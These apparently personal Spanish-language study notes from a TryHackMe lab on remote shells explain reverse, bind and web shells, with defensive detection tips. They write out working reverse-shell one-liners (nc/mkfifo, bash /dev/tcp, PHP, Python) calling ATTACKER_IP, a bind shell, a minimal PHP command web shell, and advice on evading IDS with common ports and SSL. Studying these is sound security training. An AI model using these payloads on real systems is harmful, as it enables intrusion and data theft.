---
title: Shells
nav_order: 5
---

# Shells — control remoto en ofensiva

Notas de la room *Shells Overview* de TryHackMe. Qué es un shell, los tipos (reverse, bind, web) y cómo montarlos a mano, sin Metasploit.

## En humano primero

Un **shell** es una línea de comandos para hablarle a un sistema operativo. En hacking, "conseguir un shell" significa lograr **ejecutar comandos en la máquina de la víctima** de forma remota. Es, casi siempre, el objetivo del *foothold*.

## Para qué lo usa un atacante

| Uso | Qué hace |
|---|---|
| **Control remoto** | Ejecutar comandos y software en el objetivo |
| **Escalar privilegios** | Pasar de un acceso limitado a admin/root |
| **Exfiltrar datos** | Leer y copiar información sensible |
| **Persistencia** | Crear usuarios o dejar un backdoor para volver a entrar |
| **Post-explotación** | Malware, cuentas ocultas, borrar rastros |
| **Pivoting** | Usar la máquina como trampolín hacia otras de la red |

> El primer shell suele ser solo la **puerta de entrada**. A partir de ahí se escala y se pivotea.

## Reverse shell

La **víctima se conecta a vos**. Por eso también se la llama *connect-back shell*.

```
Víctima  ──(sale la conexión)──►  Atacante (esperando)
```

**Por qué es la más usada:** los firewalls suelen bloquear lo que **entra** a una red, pero dejan salir casi todo. Como la conexión **sale** desde la víctima, pasa desapercibida.

### 1. Montar el listener (en tu máquina)

El *listener* es el programa que **espera** la conexión. Con Netcat:

```
nc -lvnp 443
```

| Flag | Qué hace |
|---|---|
| **`-l`** | *listen*: esperar una conexión |
| **`-v`** | *verbose*: mostrar detalle |
| **`-n`** | no resolver DNS, usar solo IPs |
| **`-p 443`** | puerto donde escuchar |

> **Por qué puertos como 443, 80, 53, 8080:** son los de HTTPS, HTTP, DNS, etc. La reverse shell se **camufla con tráfico legítimo** y cuesta más detectarla. Un listener en un puerto raro llama la atención.

### 2. Ejecutar el payload (en la víctima)

Se corre aprovechando la vulnerabilidad. Ejemplo, *pipe reverse shell*:

```
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc ATTACKER_IP ATTACKER_PORT >/tmp/f
```

Cómo funciona, en simple:

- **`mkfifo /tmp/f`** crea un *named pipe*, un caño de ida y vuelta entre procesos.
- **`cat /tmp/f | sh -i`** lo que entra por el caño se ejecuta como comando en un shell interactivo.
- **`2>&1`** manda también los errores, para que los veas.
- **`nc ATTACKER_IP ATTACKER_PORT`** envía la salida a tu listener.
- **`>/tmp/f`** devuelve esa salida al caño → comunicación en los dos sentidos.

`ATTACKER_IP` y `ATTACKER_PORT` son **tu** IP y el puerto de tu listener (en la AttackBox, tu IP de la VPN).

### 3. Recibís el shell

En tu listener aparece `connect to ... from ...` y un prompt de la víctima. A partir de ahí, escribís comandos como si estuvieras sentado en esa máquina.

> **Para defensa:** una conexión **saliente** hacia una IP rara, desde un servidor que normalmente no inicia conexiones, es una señal clásica de reverse shell.

## Payloads de reverse shell (Linux)

Hay **muchas formas** de iniciar la conexión, y la que uses depende de **qué haya instalado en la víctima**: bash, PHP, Python, etc. Netcat no siempre está; bash casi siempre sí. La idea es la misma en todas: abrir un socket hacia tu IP y colgarle un shell.

| Si la víctima tiene... | Payload típico |
|---|---|
| **bash** | `bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1` |
| **PHP** | `php -r '$sock=fsockopen("ATTACKER_IP",443);exec("sh <&3 >&3 2>&3");'` |
| **Python** | `python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER_IP",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'` |
| **telnet / awk / busybox** | variantes equivalentes cuando no hay nada mejor |

**El truco de bash que conviene entender:**

```
bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1
```

- **`/dev/tcp/IP/puerto`** no es un archivo real: es una **función del propio bash** que abre una conexión TCP. Por eso no necesita ni Netcat.
- **`>&`** manda salida **y** errores por esa conexión.
- **`0>&1`** redirige la entrada por el mismo canal → shell interactivo de ida y vuelta.

> **Para elegir rápido:** probá `which bash python3 php nc` en la víctima y usá el primero que exista. La variante de **Python con `pty.spawn`** da el shell más usable (TTY), por eso suele ser la preferida.

> **Un clásico de PHP:** una web shell que llama a `system()` o `exec()` puede lanzar justo uno de estos payloads. Así se conecta lo que viene con el próximo tema.

## Otros listeners (más allá de Netcat)

Netcat no es el único que recibe una reverse shell. Otras herramientas suman comodidad o cifrado:

| Herramienta | Qué aporta | Ejemplo |
|---|---|---|
| **rlwrap** | Flechas, historial y edición en el shell (lo "envuelve") | `rlwrap nc -lvnp 443` |
| **Ncat** | Versión mejorada de nc (del proyecto Nmap), con **cifrado SSL** | `ncat --ssl -lvnp 4444` |
| **socat** | Conecta dos sockets; shells más estables y con más opciones | `socat -d -d TCP-LISTEN:443 STDOUT` |

> **Por qué importa el cifrado (`ncat --ssl`):** una reverse shell con Netcat viaja **en texto plano**, así que un IDS la puede leer y detectar. Con SSL, el tráfico va cifrado y se camufla mejor. Del lado defensivo, igual delata la **conexión saliente rara**, aunque no se pueda leer su contenido.
>
> **rlwrap** es el que más vas a agradecer: sin él, en un shell crudo no funcionan ni las flechas ni el historial.


Al revés de la reverse: la **víctima abre un puerto y espera**, y **vos te conectás a ella**.

```
Atacante  ──(te conectás)──►  Víctima (escuchando en un puerto)
```

**Cuándo sirve:** cuando la víctima **no permite conexiones salientes** (y la reverse no funciona). **Su contra:** tiene que quedarse escuchando en un puerto abierto, lo que es más fácil de detectar y suele chocar con el firewall de entrada.

### 1. Montar el bind en la víctima

```
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc -l 0.0.0.0 8080 > /tmp/f
```

Casi igual al payload de la reverse, pero el Netcat va en modo **listen**:

- **`nc -l 0.0.0.0 8080`** escucha en **todas las interfaces** (`0.0.0.0`), puerto 8080. Acá está la diferencia: en la reverse, el `nc` se **conectaba** a tu IP.

> **Puertos < 1024 necesitan root.** Por eso el ejemplo usa 8080 y no 80: así corre sin privilegios.

### 2. Conectarte desde tu máquina

```
nc -nv TARGET_IP 8080
```

- **`-n`** sin DNS · **`-v`** verbose · **`TARGET_IP`** la IP de la víctima · **`8080`** el puerto que abrió.

Al conectar, obtenés el shell y ejecutás comandos.

### Reverse vs bind — el cuadro que no hay que olvidar

| | Reverse shell | Bind shell |
|---|---|---|
| **Quién escucha** | El **atacante** | La **víctima** |
| **Quién inicia** | La víctima (sale) | El atacante (entra) |
| **Pasa firewalls** | Sí, la conexión **sale** | Cuesta: la conexión **entra** |
| **Cuándo** | Lo habitual | Si no hay salida permitida |

> **Truco para no confundirlas:** fijate **quién tiene el listener**. Reverse = listener en el atacante. Bind = listener en la víctima.

## Bind shell

## Web shell

Un script subido a un **servidor web** que ejecuta comandos **a través del propio servidor**. Se accede desde el navegador, así que no necesita Netcat ni un puerto abierto: usa el puerto web (80/443) que ya está permitido.

Ejemplo mínimo en PHP (`shell.php`):

```php
<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

Toma el parámetro `cmd` de la URL y lo ejecuta. Se usa así:

```
http://victima.com/uploads/shell.php?cmd=whoami
```

El resultado de `whoami` aparece en el navegador.

### Cómo llega al servidor

El atacante sube el archivo aprovechando una vulnerabilidad web:

- **Unrestricted File Upload** (subida de archivos sin filtrar)
- **File Inclusion** (LFI/RFI)
- **Command Injection**

### Por qué gustan tanto

- **Se camuflan:** son un archivo más entre miles del sitio, difícil de encontrar.
- **Usan el puerto web:** pasan por donde el firewall ya deja pasar tráfico.
- **Persistencia:** quedan ahí para volver a entrar.

Web shells conocidas y con mucha funcionalidad (gestor de archivos, etc.): **p0wny-shell** (un solo archivo, minimalista), **b374k**, **c99**.

> **El puente con los payloads:** una web shell básica solo ejecuta comandos sueltos vía navegador, algo incómodo. Lo habitual es usarla para lanzar un **reverse shell payload** (`cmd=bash -i >& /dev/tcp/...`) y pasar a un shell interactivo completo.

> **Para defensa:** un `.php` nuevo en una carpeta de *uploads* (que debería tener solo imágenes), o un proceso `sh`/`bash` naciendo del usuario del servidor web (`www-data`), son señales fuertes de web shell.

## Resumen: cuál usar y cómo se detecta

| Tipo | Quién inicia | Cuándo lo elegís | Señal para el defensor |
|---|---|---|---|
| **Reverse** | La víctima sale hacia vos | Lo habitual: atraviesa el firewall de salida | Conexión **saliente** rara desde un server que no suele iniciarlas |
| **Bind** | Vos entrás a la víctima | Si no hay salida permitida | **Puerto nuevo abierto** escuchando en la víctima |
| **Web** | Comandos vía navegador | Hay una vuln web (upload, LFI, injection) | `.php` nuevo en *uploads*; proceso `sh`/`bash` hijo de `www-data` |

**Hilo conductor de la práctica:** un fallo web (command injection o file upload) → ejecutás un **payload** → te cae un **shell** en tu **listener**. Las tres piezas que se repiten siempre.

> **Defensa en una línea:** vigilar conexiones salientes anómalas, puertos que aparecen de la nada y procesos de shell naciendo del usuario del servidor web. Son las huellas que deja casi cualquier shell remoto.